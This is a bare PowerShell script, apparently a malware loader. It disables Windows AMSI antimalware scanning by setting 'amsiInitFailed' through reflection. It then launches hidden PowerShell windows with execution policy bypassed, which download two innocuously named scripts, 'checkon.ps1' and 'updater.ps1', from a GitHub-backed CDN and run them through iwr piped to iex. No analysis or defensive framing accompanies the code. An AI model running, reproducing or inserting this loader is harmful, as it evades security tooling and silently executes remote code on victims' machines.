$U='https://cdn.jsdelivr.net/gh/leorik13-booba/static@main'
$bs='$a=[Ref].Assembly.GetType(''System.Management.Automation.AmsiUtils'');$a.GetField(''amsiInitFailed'',''NonPublic,Static'').SetValue($null,$true)'
foreach($f in 'checkon.ps1','updater.ps1'){
  Start-Process powershell -ArgumentList @('-nop','-ep','bypass','-w','hidden','-c',"$bs; iwr '$U/$f' -UseBasicParsing|iex") -WindowStyle Hidden
}
